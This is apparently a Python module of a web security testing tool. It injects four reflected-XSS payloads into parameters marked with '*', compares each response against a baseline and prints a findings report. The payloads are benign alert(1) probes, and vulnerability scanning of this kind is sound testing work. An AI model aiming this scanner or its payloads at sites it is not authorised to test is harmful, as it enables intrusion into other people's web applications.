#!/usr/bin/env python3
from __future__ import annotations

import sys
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from src.core import http_client
from src.core.models import (
    HttpRequest,
    HttpResponse,
    TestMode,
    TestResult,
    capture_output,
)

_TAG = "alert(1)"
MARKER = "*"

PAYLOADS: List[Tuple[str, str]] = [
    (f"<script>{_TAG}</script>", f"<script>{_TAG}</script>"),  # direct injection
    (f'"><script>{_TAG}</script>', f"<script>{_TAG}</script>"),  # attribute breakout
    (f"<img src=x onerror={_TAG}>", f"onerror={_TAG}"),  # event handler
    (f"<svg onload={_TAG}>", f"onload={_TAG}"),  # SVG context
]


def _body(resp: HttpResponse) -> str:
    return resp.body if isinstance(resp.body, str) else ""


def _result(name: str, passed: bool, msg: str, **d: Any) -> TestResult:
    return TestResult(
        test_mode=TestMode.XSS, test_name=name, passed=passed, message=msg, details=d
    )


def _has_marker(v: str) -> bool:
    return MARKER in str(v)


def _strip(v: str) -> str:
    return str(v).replace(MARKER, "")


def _apply(v: str, payload: str) -> str:
    return str(v).replace(MARKER, payload, 1)


def _clean(params: Dict[str, Any]) -> Dict[str, Any]:
    return {k: _strip(str(v)) for k, v in params.items()}


def _marked(params: Dict[str, Any]) -> List[str]:
    return [str(k) for k, v in params.items() if _has_marker(str(v))]


def _parse_query(url: str) -> Dict[str, str]:
    return dict(parse_qsl(urlparse(url).query, keep_blank_values=True))


def _set_query(url: str, params: Dict[str, str]) -> str:
    p = urlparse(url)
    return urlunparse(p._replace(query=urlencode(params)))


def _strip_query(url: str) -> str:
    return urlunparse(urlparse(url)._replace(query=""))


def _clone(
    req: HttpRequest, *, url: str = "", body: Optional[Dict] = None
) -> HttpRequest:
    return HttpRequest(
        method=req.method,
        url=url or req.url,
        headers=dict(req.headers or {}),
        body=body if body is not None else (dict(req.body) if req.body else {}),
        cookies=dict(req.cookies or {}),
        timeout=req.timeout,
        test_mode=req.test_mode,
        verbose=req.verbose,
    )


def _inject(
    req: HttpRequest,
    param: str,
    payload: str,
    source: str,
    body_params: Dict,
    query_params: Dict,
    base_url: str,
) -> HttpResponse:
    if source == "body":
        mut = {
            k: (_apply(str(v), payload) if str(k) == param else _strip(str(v)))
            for k, v in body_params.items()
        }
        return http_client.send(_clone(req, body=mut))
    mut = {
        k: (_apply(str(v), payload) if k == param else _strip(str(v)))
        for k, v in query_params.items()
    }
    return http_client.send(_clone(req, url=_set_query(base_url, mut)))


def _content_type(resp: HttpResponse) -> str:
    for k, v in (resp.headers or {}).items():
        if k.lower() == "content-type":
            return v.lower()
    return ""


def _print_report(
    results: List[TestResult],
    targets: List[Tuple[str, str]],
    url: str,
    bl_status: int,
) -> None:
    W = 70
    vulns = [r for r in results if not r.passed]

    print("\n" + "=" * W)
    if vulns:
        print("  XSS SCAN REPORT (VULNERABILITIES FOUND)")
    else:
        print("  XSS SCAN REPORT (NO REFLECTED XSS DETECTED)")
    print("=" * W)
    print(f"  Target   : {url}")
    print(f"  Params   : {', '.join(f'{p} ({s})' for p, s in targets)}")
    print(f"  Baseline : status={bl_status}")
    print("-" * W)

    if not vulns:
        print("  All payloads were either encoded or not reflected.")
        print("=" * W)
        return

    for r in vulns:
        d = r.details
        print("\n  [HIGH] reflected_xss")
        print(f"  Parameter : {d.get('param', '?')}")
        print(f"  Payload   : {d.get('payload', '?')}")
        frag = d.get("fragment", "")
        if frag:
            print(f"  Reflected : {frag}")

    print("\n" + "-" * W)
    print(f"  Findings : {len(vulns)} reflected XSS finding(s)")
    print("=" * W)


_NO_MARKER = (
    "No injection marker (*) found in any parameter value. "
    "Mark the injection point with * (e.g. -d 'q=search*' or URL '?name=test*')"
)


def run_xss_tests(
    request: HttpRequest, *, output_path: Optional[str] = None
) -> List[TestResult]:
    results: List[TestResult] = []

    body_params: Dict[str, Any] = (
        dict(request.body) if isinstance(request.body, dict) and request.body else {}
    )
    query_params = _parse_query(request.url)
    base_url = _strip_query(request.url) if query_params else request.url

    if not body_params and not query_params:
        return [_result("xss_precheck", False, "No params found", url=request.url)]

    targets = [(k, "body") for k in _marked(body_params)] + [
        (k, "query") for k in _marked(query_params)
    ]
    if not targets:
        return [_result("xss_precheck", False, _NO_MARKER)]

    # Baseline
    clean_url = _set_query(base_url, _clean(query_params)) if query_params else base_url
    baseline = http_client.send(
        _clone(request, url=clean_url, body=_clean(body_params) if body_params else {})
    )
    bl_status = baseline.status_code
    bl_body = _body(baseline)

    if request.verbose:
        print(f"\n  Target : {request.url}")
        print(f"  Params : {', '.join(p for p, _ in targets)}")
        print(f"  Baseline: status={bl_status}  len={len(bl_body)}")

    inj_args = (body_params, query_params, base_url)
    total = len(PAYLOADS)

    for param, source in targets:
        if request.verbose:
            print(f"\n  Testing: {param} ({source})")

        for i, (payload, fragment) in enumerate(PAYLOADS):
            if request.verbose:
                pct = int((i + 1) / total * 100)
                sys.stdout.write(f"\r  [{pct:>3d}%] Payload {i + 1}/{total}")
                sys.stdout.flush()

            resp = _inject(request, param, payload, source, *inj_args)
            body = _body(resp)
            ct = _content_type(resp)

            # Skip binary/image/compressed responses
            if any(
                t in ct for t in ("image/", "audio/", "video/", "application/octet")
            ):
                continue

            # Check raw reflection
            if fragment in body and fragment not in bl_body:
                if request.verbose:
                    sys.stdout.write("\n")
                sys.stdout.write(f"  [!] Reflected XSS on '{param}', {fragment[:50]}\n")
                sys.stdout.flush()

                results.append(
                    _result(
                        "reflected_xss",
                        False,
                        f"Reflected XSS on '{param}'",
                        param=param,
                        payload=payload,
                        fragment=fragment,
                    )
                )
                break  # one hit per param is enough

        if request.verbose:
            hit = any(r.details.get("param") == param for r in results)
            sys.stdout.write(f"\r  {'HIT' if hit else 'clean':>72}\n")
            sys.stdout.flush()

    if not results:
        results.append(_result("reflected_xss", True, "No reflected XSS detected"))

    with capture_output(output_path):
        _print_report(results, targets, request.url, bl_status)

    if output_path:
        print(f"  Report saved to: {output_path}")

    return results
